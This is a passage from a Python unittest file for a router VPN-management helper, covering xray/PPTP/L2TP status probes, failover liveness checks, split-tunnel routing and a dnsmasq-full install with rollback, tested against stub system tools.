        (self.root / 'xray').mkdir(parents=True, exist_ok=True)
        (self.root / 'xray' / 'config.json').write_text(json.dumps({
            'inbounds': [{'tag': 'tun-in', 'protocol': 'tun', 'settings': {'name': 'xray0'}}],
        }))
        svc = self.root / 'services' / 'xray'
        svc.write_text('#!/bin/sh\necho "$1" >> "$FIXTURE_ROOT/xray-svc-calls"\nexit 0\n')
        svc.chmod(0o755)
        for tool in ('awg', 'wg'):
            p = self.bin / tool
            p.write_text(f'#!/bin/sh\necho "{tool} $*" >> "$FIXTURE_ROOT/wg-calls"\nexit 0\n')
            p.chmod(0o755)

        res_restart = self.run_helper('restart-vpn', 'xray')
        self.assertIn('ok\n', res_restart.stdout)

        res_down = self.run_helper('iface-down', 'xray')
        self.assertIn('ok\n', res_down.stdout)

        res_up = self.run_helper('iface-up', 'xray')
        self.assertIn('ok\n', res_up.stdout)

        calls = (self.root / 'xray-svc-calls').read_text().splitlines()
        self.assertEqual(calls, ['restart', 'stop', 'start'])
        self.assertFalse((self.root / 'wg-calls').exists())

    def test_kmod_tun_is_allowlisted(self):
        opkg = self.bin / 'opkg'
        opkg.write_text('#!/bin/sh\n[ "$1" = list-installed ] && echo "xray-core - 26.11.9"\nexit 0\n')
        opkg.chmod(0o755)
        out = self.run_helper('pkg-status').stdout
        self.assertIn('pkg:kmod-tun|', out)

    def test_xray_probe_ignores_icmp_echo_and_requires_real_tcp_response(self):
        self.xray_fixture(rx='1000')
        (self.root / 'vpnsplit' / 'dns.conf').write_text('GLOBAL_DNS="198.51.100.53"\n')
        ping_log = self.root / 'ping-calls'
        ping_bin = self.bin / 'ping'
        ping_bin.write_text(f'#!/bin/sh\necho "$*" >> "{ping_log}"\nexit 0\n')
        ping_bin.chmod(0o755)
        curl_bin = self.bin / 'curl'
        # Remote server does not respond (curl timeout 28), while ping through tun succeeds locally
        curl_bin.write_text('#!/bin/sh\nexit 28\n')
        curl_bin.chmod(0o755)

        out = self.run_helper('status').stdout
        self.assertIn('xray0_svc=running\n', out)
        self.assertIn('xray0_present=1\n', out)
        self.assertIn('xray0_probe=0\n', out)
        self.assertIn('probe_xray0=0\n', out)
        self.assertIn('probe_xray0_ok=0\n', out)
        if ping_log.exists():
            self.assertNotIn('xray0', ping_log.read_text())

        # Real remote response (e.g. TLS cert mismatch 60 from remote IP) -> alive
        curl_bin.write_text('#!/bin/sh\nexit 60\n')
        out_ok = self.run_helper('status').stdout
        self.assertIn('xray0_probe=1\n', out_ok)
        self.assertIn('probe_xray0=1\n', out_ok)
        self.assertIn('probe_xray0_ok=1\n', out_ok)

        # TCP RST / Connection refused (exit 7) must NOT count as alive
        curl_log = self.root / 'curl-calls'
        curl_bin.write_text(f'#!/bin/sh\necho "$*" >> "{curl_log}"\nexit 7\n')
        out_refused = self.run_helper('status').stdout
        self.assertIn('xray0_probe=0\n', out_refused)
        self.assertIn('probe_xray0=0\n', out_refused)
        self.assertIn('probe_xray0_ok=0\n', out_refused)
        self.assertIn('http://198.51.100.53:53/', curl_log.read_text())

    def test_xray_failover_script_does_not_use_icmp_as_liveliness(self):
        self.xray_fixture(rx='1000')
        (self.root / 'vpnsplit' / 'dns.conf').write_text('GLOBAL_DNS="198.51.100.53"\n')
        # Deploy failover.sh via restart-vpn
        self.run_helper('restart-vpn', 'xray')
        failover = self.root / 'vpnsplit' / 'failover.sh'
        self.assertTrue(failover.exists())
        body = failover.read_text()
        self.assertIn('is_xray_dev', body)
        self.assertIn('curl --interface', body)
        # Extract functions from failover.sh (before set_active / main loop) and test check_dev xray0
        funcs = body.split('\nset_active()')[0]
        env = dict(os.environ)
        env['PATH'] = f"{self.bin}:{env['PATH']}"
        env['FIXTURE_ROOT'] = str(self.root)
        env['UCI_DB'] = str(self.root / 'uci.db')
        # ping succeeds, curl times out -> check_dev xray0 must fail
        (self.bin / 'ping').write_text('#!/bin/sh\nexit 0\n')
        (self.bin / 'ping').chmod(0o755)
        (self.bin / 'curl').write_text('#!/bin/sh\nexit 28\n')
        (self.bin / 'curl').chmod(0o755)
        r_fail = subprocess.run(['sh', '-c', funcs + '\ncheck_dev xray0'], env=env, capture_output=True, text=True, timeout=5)
        self.assertNotEqual(r_fail.returncode, 0)
        # curl succeeds -> check_dev xray0 must succeed
        (self.bin / 'curl').write_text('#!/bin/sh\nexit 0\n')
        r_ok = subprocess.run(['sh', '-c', funcs + '\ncheck_dev xray0'], env=env, capture_output=True, text=True, timeout=5)
        self.assertEqual(r_ok.returncode, 0)
        # curl connection refused (exit 7) -> check_dev xray0 must NOT treat refused as alive
        (self.bin / 'curl').write_text('#!/bin/sh\nexit 7\n')
        r_refused = subprocess.run(['sh', '-c', funcs + '\ncheck_dev xray0'], env=env, capture_output=True, text=True, timeout=5)
        self.assertNotEqual(r_refused.returncode, 0)

    def test_diag_path_distinguishes_nxdomain_from_dns_timeout(self):
        nslookup = self.bin / 'nslookup'
        # Timeout / unreachable DNS -> dns_error, NOT nxdomain
        nslookup.write_text('#!/bin/sh\necho ";; connection timed out; no servers could be reached" >&2\nexit 1\n')
        nslookup.chmod(0o755)
        out_timeout = self.run_helper('diag', 'path', 'example.com').stdout
        self.assertIn('noresolve=1\n', out_timeout)
        self.assertIn('noresolve_reason=dns_error\n', out_timeout)
        self.assertNotIn('noresolve_reason=nxdomain', out_timeout)

        # NXDOMAIN -> nxdomain
        nslookup.write_text('#!/bin/sh\necho "** server can\x27t find nope.invalid: NXDOMAIN" >&2\nexit 1\n')
        out_nx = self.run_helper('diag', 'path', 'nope.invalid').stdout
        self.assertIn('noresolve=1\n', out_nx)
        self.assertIn('noresolve_reason=nxdomain\n', out_nx)

        # AAAA-only host -> ipv6_only, NOT dns_error
        nslookup.write_text('#!/bin/sh\nprintf "Name:\\tv6only.example\\nAddress: 2001:db8::1\\n"\nexit 0\n')
        out_v6 = self.run_helper('diag', 'path', 'v6only.example').stdout
        self.assertIn('noresolve=1\n', out_v6)
        self.assertIn('noresolve_reason=ipv6_only\n', out_v6)
        self.assertNotIn('noresolve_reason=dns_error', out_v6)

    def test_xray_apply_fails_when_vpn_scripts_cannot_be_installed(self):
        self.xray_fixture(rx='1000')
        tun_dev = self.root / 'tun-dev'
        tun_dev.write_text('tun\n')
        self.env['PILOT_TUN_DEV'] = str(tun_dev)
        xray_bin = self.bin / 'xray'
        xray_bin.write_text('#!/bin/sh\nexit 0\n')
        xray_bin.chmod(0o755)
        svc = self.root / 'services' / 'xray'
        svc.write_text('#!/bin/sh\nexit 0\n')
        svc.chmod(0o755)
        # Remove existing tunnel-routes.sh and block creating files in vpnsplit/
        vpnsplit = self.root / 'vpnsplit'
        for name in ('tunnel-routes.sh', 'route.sh'):
            p = vpnsplit / name
            if p.exists():
                p.unlink()
        vpnsplit.chmod(0o555)
        try:
            res = self.run_helper(
                'xray-apply', 'xray', 'repair',
                stdin='{"inbounds":[{"tag":"tun-in","protocol":"tun","settings":{"name":"xray0"}}],"outbounds":[{"protocol":"freedom"}]}',
                ok=False,
            )
            self.assertNotEqual(res.returncode, 0)
            self.assertIn('could not install vpn scripts', res.stderr)
            self.assertNotIn('ok\n', res.stdout)
        finally:
            vpnsplit.chmod(0o755)

    def test_pptp_and_l2tp_live_status_health_probe_iface_list_and_stats(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.wan.device': 'eth1',
            'network.pptp': 'interface',
            'network.pptp.proto': 'pptp',
            'network.pptp.server': '10.64.0.1',
            'network.pptp.username': 'rptest',
            'network.pptp.pilot_uplink': 'wan',
            'network.pptp.pppd_options': 'require-mppe-128',
            'network.work': 'interface',
            'network.work.proto': 'l2tp',
            'network.work.server': '10.64.0.1',
            'network.work.username': 'rptest',
            'firewall.@zone[0].name': 'wan',
            'firewall.@zone[0].network': 'wan',
            'firewall.@zone[1].name': 'vpn',
            'firewall.@zone[1].network': ['pptp', 'work'],
        }))
        (self.router / 'dns.conf').write_text('GLOBAL_DNS="8.8.8.8"\n')
        for dev, rx, tx in (('eth1', '100', '200'), ('pptp-pptp', '14320', '10784'), ('l2tp-work', '2048', '1024')):
            sdir = self.root / 'sys-net' / dev / 'statistics'
            sdir.mkdir(parents=True, exist_ok=True)
            (sdir / 'rx_bytes').write_text(rx + '\n')
            (sdir / 'tx_bytes').write_text(tx + '\n')
        (self.root / 'sys-net' / 'pptp-pptp' / 'operstate').write_text('unknown\n')
        (self.root / 'sys-net' / 'l2tp-work' / 'operstate').write_text('unknown\n')
        (self.root / 'ip_route.txt').write_text('default via 10.65.0.1 dev pptp-pptp\n')
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='10.0.2.15', nexthop='10.0.2.2', dns=['10.0.2.3'])
        self._install_fake_ubus(status_map={
            'wan': {
                'up': True, 'l3_device': 'eth1', 'device': 'eth1', 'proto': 'dhcp', 'uptime': 500,
                'ipv4-address': [{'address': '10.0.2.15', 'mask': 24}],
                'route': [{'target': '0.0.0.0', 'mask': 0, 'nexthop': '10.0.2.2'}],
                'dns-server': ['10.0.2.3'],
            },
            'pptp': {
                'up': True, 'l3_device': 'pptp-pptp', 'proto': 'pptp', 'uptime': 2800,
                'ipv4-address': [{'address': '10.65.0.10', 'mask': 32, 'ptpaddress': '10.65.0.1'}],
                'route': [{'target': '0.0.0.0', 'mask': 0, 'nexthop': '10.65.0.1'}],
                'dns-server': ['1.1.1.1', '8.8.8.8'],
                'data': {'zone': 'vpn'},
            },
            'work': {
                'up': True, 'l3_device': 'l2tp-work', 'proto': 'l2tp', 'uptime': 120,
                'ipv4-address': [{'address': '10.66.0.10', 'mask': 32, 'ptpaddress': '10.66.0.1'}],
                'route': [{'target': '0.0.0.0', 'mask': 0, 'nexthop': '10.66.0.1'}],
                'dns-server': ['1.1.1.1', '8.8.8.8'],
                'data': {'zone': 'vpn'},
            },
        })
        self.env['PING_OK'] = '10.0.2.2 10.0.2.3 8.8.8.8'

        health_out = self.run_helper('health').stdout
        self.assertIn('pptp_type=pptp\n', health_out)
        self.assertIn('pptp_dev=pptp-pptp\n', health_out)
        self.assertIn('pptp_present=1\n', health_out)
        self.assertNotIn('pptp_hs_age', health_out)
        self.assertIn('work_type=l2tp\n', health_out)
        self.assertIn('work_dev=l2tp-work\n', health_out)
        self.assertIn('work_present=1\n', health_out)
        self.assertNotIn('work_hs_age', health_out)

        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        status_out = self.run_helper('status').stdout
        self.assertIn('pptp_type=pptp\n', status_out)
        self.assertIn('pptp_dev=pptp-pptp\n', status_out)
        self.assertIn('pptp_present=1\n', status_out)
        self.assertIn('pptp_endpoint=10.64.0.1\n', status_out)
        self.assertIn('pptp_addr=10.65.0.10\n', status_out)
        self.assertIn('pptp_rx=14320\n', status_out)
        self.assertIn('pptp_tx=10784\n', status_out)
        self.assertIn('pptp_probe=1\n', status_out)
        self.assertIn('probe_pptp_ok=1\n', status_out)
        self.assertIn('work_present=1\n', status_out)
        self.assertIn('work_probe=1\n', status_out)
        self.assertIn('probe_work_ok=1\n', status_out)
        ping_ifaces = [a[a.index('-I') + 1] for a in self.logged_commands('ping') if '-I' in a]
        self.assertIn('pptp-pptp', ping_ifaces)
        self.assertIn('l2tp-work', ping_ifaces)
        self.assertNotIn('pptp', ping_ifaces)
        self.assertNotIn('work', ping_ifaces)

        self.run_helper('probe')
        probe_text = (self.root / 'pilot-probe').read_text()
        self.assertIn('probe_pptp_ok=1\n', probe_text)
        self.assertIn('probe_work_ok=1\n', probe_text)

        ifaces = json.loads(self.run_helper('iface-list').stdout)
        by_name = {row['name']: row for row in ifaces}
        pptp_row = by_name['pptp']
        self.assertTrue(pptp_row['isUp'])
        self.assertEqual(pptp_row['device'], 'pptp-pptp')
        self.assertEqual(pptp_row['vpnType'], 'pptp')
        self.assertEqual(pptp_row['rxBytes'], 14320)
        self.assertEqual(pptp_row['txBytes'], 10784)
        work_row = by_name['work']
        self.assertTrue(work_row['isUp'])
        self.assertEqual(work_row['device'], 'l2tp-work')
        self.assertEqual(work_row['vpnType'], 'l2tp')
        self.assertEqual(work_row['rxBytes'], 2048)

        stats_out = self.run_helper('stats').stdout
        self.assertIn('wan_dev=eth1\n', stats_out)
        self.assertIn('if_pptp-pptp_rx=14320\n', stats_out)
        self.assertIn('if_l2tp-work_rx=2048\n', stats_out)

        # Down state: interface is really down when kernel device and ubus up are absent.
        shutil.rmtree(self.root / 'sys-net' / 'pptp-pptp')
        self._install_fake_ubus(status_map={
            'wan': {'up': True, 'l3_device': 'eth1', 'device': 'eth1', 'proto': 'dhcp'},
            'pptp': {'up': False, 'proto': 'pptp'},
            'work': {'up': True, 'l3_device': 'l2tp-work', 'proto': 'l2tp'},
        })
        down_health = self.run_helper('health').stdout
        self.assertIn('pptp_present=0\n', down_health)
        down_ifaces = {row['name']: row for row in json.loads(self.run_helper('iface-list').stdout)}
        self.assertFalse(down_ifaces['pptp']['isUp'])
        self.assertIsNone(down_ifaces['pptp']['device'])
        self.assertIsNone(down_ifaces['pptp']['rxBytes'])
        self.assertTrue(down_ifaces['work']['isUp'])

    def test_pptp_l2tp_tunnel_routes_splits_by_user_lists_only(self):
        # Remove pre-seeded stub tunnel-routes.sh so set-mode deploys the real generated script
        (self.router / 'tunnel-routes.sh').unlink(missing_ok=True)
        (self.router / 'route.sh').unlink(missing_ok=True)
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.wan.device': 'eth1',
            'network.pptp': 'interface',
            'network.pptp.proto': 'pptp',
            'network.pptp.defaultroute': '0',
            'network.pptp.server': '10.64.0.1',
            'firewall.@zone[0].name': 'wan',
            'firewall.@zone[0].network': 'wan',
            'firewall.@zone[1].name': 'vpn',
            'firewall.@zone[1].network': 'pptp',
        }))
        (self.root / 'sys-net' / 'pptp-pptp').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'eth1').mkdir(parents=True, exist_ok=True)
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='10.0.2.15', nexthop='10.0.2.2', dns=['10.0.2.3'])
        self._install_fake_ubus(status_map={
            'wan': {'up': True, 'l3_device': 'eth1', 'device': 'eth1', 'proto': 'dhcp', 'route': [{'target': '0.0.0.0', 'mask': 0, 'nexthop': '10.0.2.2'}]},
            'pptp': {'up': True, 'l3_device': 'pptp-pptp', 'proto': 'pptp'},
        })
        (self.root / 'ip_route.txt').write_text('default via 10.0.2.2 dev eth1 metric 100\n')
        (self.router / 'dns.conf').write_text('RU_DNS="10.0.2.3"\nGLOBAL_DNS="8.8.8.8"\n')
        self.env['PING_OK'] = '8.8.8.8'
        self.env['TEST_FULL'] = '0'

        # (1) No user lists -> default route goes via pptp-pptp (metric 1) and table 100 via pptp-pptp
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        res = self.run_helper('set-mode', 'auto')
        self.assertIn('state=pptp\n', res.stdout)
        self.assertEqual((self.root / 'active').read_text().strip(), 'pptp')
        ip_cmds = self.logged_commands('ip')
        self.assertIn(['route', 'replace', 'default', 'dev', 'pptp-pptp', 'metric', '1'], ip_cmds)
        self.assertIn(['route', 'replace', 'default', 'dev', 'pptp-pptp', 'table', '100'], ip_cmds)

        # (2) Only VPN lists -> default stays via WAN (del default dev pptp-pptp), VPN lists use table 100
        (self.root / 'dnsmasq.d' / 'user-vpn.conf').write_text('nftset=/example.com/4#inet#fw4#vpn4\n')
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        tr_res = subprocess.run(['/bin/sh', str(self.router / 'tunnel-routes.sh')], env=self.env, capture_output=True, text=True)
        self.assertEqual(tr_res.returncode, 0, tr_res.stderr)
        ip_cmds_vpn = self.logged_commands('ip')
        self.assertNotIn(['route', 'replace', 'default', 'dev', 'pptp-pptp', 'metric', '1'], ip_cmds_vpn)
        self.assertIn(['route', 'del', 'default', 'dev', 'pptp-pptp', 'metric', '1'], ip_cmds_vpn)
        self.assertIn(['route', 'replace', 'default', 'dev', 'pptp-pptp', 'table', '100'], ip_cmds_vpn)

        # (3) Only direct list -> direct list uses table 200 (WAN eth1), default goes via pptp-pptp
        (self.root / 'dnsmasq.d' / 'user-vpn.conf').unlink()
        (self.root / 'dnsmasq.d' / 'user-direct.conf').write_text('nftset=/example.ru/4#inet#fw4#direct4\n')
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        tr_res2 = subprocess.run(['/bin/sh', str(self.router / 'tunnel-routes.sh')], env=self.env, capture_output=True, text=True)
        self.assertEqual(tr_res2.returncode, 0, tr_res2.stderr)
        ip_cmds_dir = self.logged_commands('ip')
        self.assertIn(['route', 'replace', 'default', 'dev', 'pptp-pptp', 'metric', '1'], ip_cmds_dir)
        self.assertIn(['route', 'replace', 'table', '200', 'default', 'via', '10.0.2.2', 'dev', 'eth1'], ip_cmds_dir)
        self.assertIn(['route', 'replace', 'default', 'dev', 'pptp-pptp', 'table', '100'], ip_cmds_dir)

    def _install_fake_df(self, free_kb=4096):
        df = self.bin / 'df'
        df.write_text(
            '#!/usr/bin/env python3\n'
            'import os\n'
            f'kb = int(os.environ.get("TEST_DF_KB", "{free_kb}"))\n'
            'print("Filesystem           1K-blocks      Used Available Use% Mounted on")\n'
            'print(f"/dev/root                16384     {16384-kb}     {kb}  50% /overlay")\n'
        )
        df.chmod(0o755)

    def _install_fake_dnsmasq_binary(self, nftset=False):
        dm = self.bin / 'dnsmasq'
        dm.write_text(
            '#!/usr/bin/env python3\n'
            'import os, sys\n'
            'root = os.environ["FIXTURE_ROOT"]\n'
            'flag = os.path.join(root, "dnsmasq_nftset")\n'
            'has_nft = open(flag).read().strip() == "1" if os.path.exists(flag) else False\n'
            'if "--version" in sys.argv:\n'
            '    opts = "IPv6 GNU-getopt no-DBus UBus no-i18n no-IDN DHCP DHCPv6 no-Lua TFTP conntrack ipset nftset auth" if has_nft else "IPv6 GNU-getopt no-DBus UBus no-i18n no-IDN DHCP DHCPv6 no-Lua TFTP conntrack ipset no-nftset auth"\n'
            '    print("Dnsmasq version 2.90")\n'
            '    print(f"Compile time options: {opts}")\n'
            '    sys.exit(0)\n'
            'sys.exit(0)\n'
        )
        dm.chmod(0o755)
        (self.root / 'dnsmasq_nftset').write_text('1' if nftset else '0')

    def test_domains_reports_dnsmasq_nftset_flag(self):
        self._install_fake_dnsmasq_binary(nftset=False)
        res0 = self.run_helper('domains')
        self.assertIn('dnsmasq_nftset=0', res0.stdout)

        (self.root / 'dnsmasq_nftset').write_text('1')
        res1 = self.run_helper('domains')
        self.assertIn('dnsmasq_nftset=1', res1.stdout)

    def test_dnsmasq_install_opkg_check_download_swap_verify_and_rollback(self):
        self._install_fake_df(free_kb=4096)
        self._install_fake_dnsmasq_binary(nftset=False)
        dl_dir = self.root / 'dm_dl'
        bak_dir = self.root / 'dm_bak'
        etc_dhcp = self.root / 'etc_dhcp'
        etc_dhcp.write_text("config dnsmasq\n\toption domainneeded '1'\n")
        init_dm = self.root / 'init_dnsmasq'
        init_dm.write_text(
            '#!/bin/sh\n'
            'echo "$1" >> "${FIXTURE_ROOT}/init_log.txt"\n'
            'if [ "$1" = "enabled" ] && [ "${TEST_DM_DISABLED:-0}" = "1" ]; then exit 1; fi\n'
            'exit 0\n'
        )
        init_dm.chmod(0o755)
        pidof = self.bin / 'pidof'
        pidof.write_text('#!/bin/sh\necho 1234\n')
        pidof.chmod(0o755)

        opkg = self.bin / 'opkg'
        opkg.write_text(
            '#!/usr/bin/env python3\n'
            'import os, pathlib, sys\n'
            'root = pathlib.Path(os.environ["FIXTURE_ROOT"])\n'
            'args = sys.argv[1:]\n'
            '(root / "opkg_log.txt").open("a").write(" ".join(args) + "\\n")\n'
            'state_file = root / "installed_pkg"\n'
            'if not state_file.exists(): state_file.write_text("dnsmasq")\n'
            'installed = state_file.read_text().strip()\n'
            'if args[:1] == ["status"]:\n'
            '    pkg = args[1] if len(args) > 1 else ""\n'
            '    if pkg == installed:\n'
            '        print("Status: install ok installed")\n'
            '        print("Version: 2.90")\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["update"]:\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["info"] and args[1:] == ["dnsmasq-full"]:\n'
            '    if os.environ.get("TEST_MISSING_PKG") == "1": sys.exit(1)\n'
            '    print("Package: dnsmasq-full")\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["download"]:\n'
            '    pkg = args[1]\n'
            '    if pkg == "dnsmasq-full" and os.environ.get("TEST_FAIL_DL") == "1": sys.exit(1)\n'
            '    pathlib.Path(f"{pkg}_2.90.ipk").write_text("fake")\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["remove"]:\n'
            '    state_file.write_text("")\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["install"]:\n'
            '    if "--download-only" in args:\n'
            '        if os.environ.get("TEST_FAIL_DL") == "1": sys.exit(1)\n'
            '        cache = pathlib.Path(args[args.index("--cache") + 1])\n'
            '        (cache / "dnsmasq-full_2.90.ipk").write_text("fake")\n'
            '        sys.exit(0)\n'
            '    joined = " ".join(args)\n'
            '    if "dnsmasq-full" in joined:\n'
            '        state_file.write_text("dnsmasq-full")\n'
            '        # Simulate package overwrite of /etc/config/dhcp unless helper restores it.\n'
            '        pathlib.Path(os.environ["PILOT_DNSMASQ_ETC_DHCP"]).write_text("wiped")\n'
            '        if os.environ.get("TEST_KEEP_NO_NFTSET") != "1":\n'
            '            (root / "dnsmasq_nftset").write_text("1")\n'
            '    elif "dnsmasq" in joined:\n'
            '        state_file.write_text("dnsmasq")\n'
            '        (root / "dnsmasq_nftset").write_text("0")\n'
            '    sys.exit(0)\n'
            'sys.exit(1)\n'
        )
        opkg.chmod(0o755)

        self.env['PILOT_DNSMASQ_DL_DIR'] = str(dl_dir)
        self.env['PILOT_DNSMASQ_BAK_DIR'] = str(bak_dir)
        self.env['PILOT_DNSMASQ_ETC_DHCP'] = str(etc_dhcp)
        self.env['PILOT_DNSMASQ_INIT'] = str(init_dm)
        self.env['PILOT_DNSMASQ_DF_ROOT'] = str(self.root)
        self.env['PILOT_DNSMASQ_TMP_ROOT'] = str(self.root)

        # (1) Low space fails at check step.
        self.env['TEST_DF_KB'] = '512'
        low = self.run_helper('dnsmasq-install', 'check', ok=False)
        self.env.pop('TEST_DF_KB', None)
        self.assertIn('step=check: insufficient space', low.stderr)

        # (2) Missing repo package fails at check step.
        self.env['TEST_MISSING_PKG'] = '1'
        miss = self.run_helper('dnsmasq-install', 'check', ok=False)
        self.env.pop('TEST_MISSING_PKG', None)
        self.assertIn('step=check: dnsmasq-full not found', miss.stderr)

        # (3) Download failure fails at download step.
        self.env['TEST_FAIL_DL'] = '1'
        dl_fail = self.run_helper('dnsmasq-install', 'download', ok=False)
        self.env.pop('TEST_FAIL_DL', None)
        self.assertIn('step=download: failed to download dnsmasq-full', dl_fail.stderr)

        # (4) Verify failure rolls back to dnsmasq and restores /etc/config/dhcp.
        self.env['TEST_KEEP_NO_NFTSET'] = '1'
        self.assertEqual(self.run_helper('dnsmasq-install', 'check').returncode, 0)
        self.assertEqual(self.run_helper('dnsmasq-install', 'download').returncode, 0)
        self.assertEqual(self.run_helper('dnsmasq-install', 'swap').returncode, 0)
        ver_fail = self.run_helper('dnsmasq-install', 'verify', ok=False)
        self.env.pop('TEST_KEEP_NO_NFTSET', None)
        self.assertIn('step=verify: installed dnsmasq does not support nftset', ver_fail.stderr)
        self.assertEqual((self.root / 'installed_pkg').read_text().strip(), 'dnsmasq')
        self.assertIn("option domainneeded '1'", etc_dhcp.read_text())

        # (4b) Disabled autostart fails at verify and restores enabled+running dnsmasq.
        self.env['TEST_DM_DISABLED'] = '1'
        self.assertEqual(self.run_helper('dnsmasq-install', 'check').returncode, 0)
        self.assertEqual(self.run_helper('dnsmasq-install', 'download').returncode, 0)
        self.assertEqual(self.run_helper('dnsmasq-install', 'swap').returncode, 0)
        dis_fail = self.run_helper('dnsmasq-install', 'verify', ok=False)
        self.env.pop('TEST_DM_DISABLED', None)
        self.assertIn('step=verify: dnsmasq autostart is not enabled', dis_fail.stderr)
        self.assertEqual((self.root / 'installed_pkg').read_text().strip(), 'dnsmasq')
        init_lines = (self.root / 'init_log.txt').read_text().splitlines()
        self.assertEqual(init_lines[-2:], ['enable', 'restart'])

        # (5) Full success under Safe Apply + safe-rollback package revert.
        (self.root / 'init_log.txt').unlink(missing_ok=True)
        self.run_helper('safe-arm', '90', 'dhcp', stdin='dnsmasq-full\n')
        self.assertEqual(self.run_helper('dnsmasq-install', 'check').returncode, 0)
        self.assertEqual(self.run_helper('dnsmasq-install', 'download').returncode, 0)
        self.assertEqual(self.run_helper('dnsmasq-install', 'swap').returncode, 0)
        ver_ok = self.run_helper('dnsmasq-install', 'verify')
        self.assertIn('nftset=1', ver_ok.stdout)
        self.assertIn('running=1', ver_ok.stdout)
        self.assertIn('enabled=1', ver_ok.stdout)
        init_lines = (self.root / 'init_log.txt').read_text().splitlines()
        self.assertIn('enable', init_lines)
        self.assertIn('restart', init_lines)
        self.assertIn('enabled', init_lines)
        self.assertEqual((self.root / 'installed_pkg').read_text().strip(), 'dnsmasq-full')
        self.assertIn("option domainneeded '1'", etc_dhcp.read_text())

        # Rolling back Safe Apply restores standard dnsmasq enabled and running.
        (self.root / 'init_log.txt').unlink(missing_ok=True)
        self.run_helper('safe-rollback')
        self.assertEqual((self.root / 'installed_pkg').read_text().strip(), 'dnsmasq')
        rb_init_lines = (self.root / 'init_log.txt').read_text().splitlines()
        self.assertEqual(rb_init_lines[-2:], ['enable', 'restart'])

    def test_dnsmasq_install_apk_success_and_rollback(self):
        self._install_fake_df(free_kb=4096)
        self._install_fake_dnsmasq_binary(nftset=False)
        # Hide opkg if present and install fake apk.
        (self.bin / 'opkg').unlink(missing_ok=True)
        dl_dir = self.root / 'dm_dl_apk'
        bak_dir = self.root / 'dm_bak_apk'
        etc_dhcp = self.root / 'etc_dhcp_apk'
        etc_dhcp.write_text("config dnsmasq\n\toption local '/lan/'\n")
        init_dm = self.root / 'init_dnsmasq_apk'
        init_dm.write_text('#!/bin/sh\nexit 0\n')
        init_dm.chmod(0o755)
        pidof = self.bin / 'pidof'
        pidof.write_text('#!/bin/sh\necho 2222\n')
        pidof.chmod(0o755)

        apk = self.bin / 'apk'
        apk.write_text(
            '#!/usr/bin/env python3\n'
            'import os, pathlib, sys\n'
            'root = pathlib.Path(os.environ["FIXTURE_ROOT"])\n'
            'args = sys.argv[1:]\n'
            'state_file = root / "installed_apk"\n'
            'if not state_file.exists(): state_file.write_text("dnsmasq")\n'
            'installed = state_file.read_text().strip()\n'
            'if args[:1] == ["update"]: sys.exit(0)\n'
            'if args[:1] == ["search"]:\n'
            '    print("dnsmasq-full-2.90-r1")\n'
            '    sys.exit(0)\n'
            'if args[:2] == ["info", "-e"]:\n'
            '    sys.exit(0 if args[2] == installed else 1)\n'
            'if args[:1] == ["fetch"]:\n'
            '    out_dir = pathlib.Path(args[args.index("-o") + 1])\n'
            '    pkg = args[-1]\n'
            '    (out_dir / f"{pkg}-2.90.apk").write_text("fake")\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["del"]:\n'
            '    state_file.write_text("")\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["add"]:\n'
            '    joined = " ".join(args)\n'
            '    if "dnsmasq-full" in joined:\n'
            '        state_file.write_text("dnsmasq-full")\n'
            '        (root / "dnsmasq_nftset").write_text("1")\n'
            '    elif "dnsmasq" in joined:\n'
            '        state_file.write_text("dnsmasq")\n'
            '        (root / "dnsmasq_nftset").write_text("0")\n'
            '    sys.exit(0)\n'
            'sys.exit(1)\n'
        )
        apk.chmod(0o755)

        self.env['PATH'] = f"{self.bin}:/usr/bin:/bin"
        self.env['PILOT_DNSMASQ_DL_DIR'] = str(dl_dir)
        self.env['PILOT_DNSMASQ_BAK_DIR'] = str(bak_dir)
        self.env['PILOT_DNSMASQ_ETC_DHCP'] = str(etc_dhcp)
        self.env['PILOT_DNSMASQ_INIT'] = str(init_dm)
        self.env['PILOT_DNSMASQ_DF_ROOT'] = str(self.root)
        self.env['PILOT_DNSMASQ_TMP_ROOT'] = str(self.root)

        chk = self.run_helper('dnsmasq-install', 'check')
        self.assertIn('manager=apk', chk.stdout)
        self.assertEqual(self.run_helper('dnsmasq-install', 'download').returncode, 0)
        self.assertEqual(self.run_helper('dnsmasq-install', 'swap').returncode, 0)
        ver = self.run_helper('dnsmasq-install', 'verify')
        self.assertIn('nftset=1', ver.stdout)
        self.assertEqual((self.root / 'installed_apk').read_text().strip(), 'dnsmasq-full')
        self.assertIn("option local '/lan/'", etc_dhcp.read_text())

        rb = self.run_helper('dnsmasq-install', 'rollback')
        self.assertIn('step=rollback', rb.stdout)
        self.assertEqual((self.root / 'installed_apk').read_text().strip(), 'dnsmasq')

    def test_iface_set_dhcp_static_dhcp_cleans_extraneous_fields(self):
        uci_config = {
            "network.wan": "interface",
            "network.wan.proto": "dhcp",
            "network.wan.device": "eth1",
            "firewall.@zone[0].name": "wan",
            "firewall.@zone[0].network": ["wan"],
        }
        (self.root / 'uci.json').write_text(json.dumps(uci_config))

        # Switch dhcp -> static
        self.run_helper('iface-set', 'wan', stdin="proto=static\nipaddr=10.0.0.2\nnetmask=255.255.255.0\ngateway=10.0.0.1\nbroadcast=10.0.0.255\ndns=1.1.1.1\n")
        db_static = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db_static['network.wan.proto'], 'static')
        self.assertEqual(db_static['network.wan.ipaddr'], '10.0.0.2')
        self.assertEqual(db_static['network.wan.netmask'], '255.255.255.0')

        # Switch static -> dhcp (including explicit empty deletes): static fields and dns are deleted!
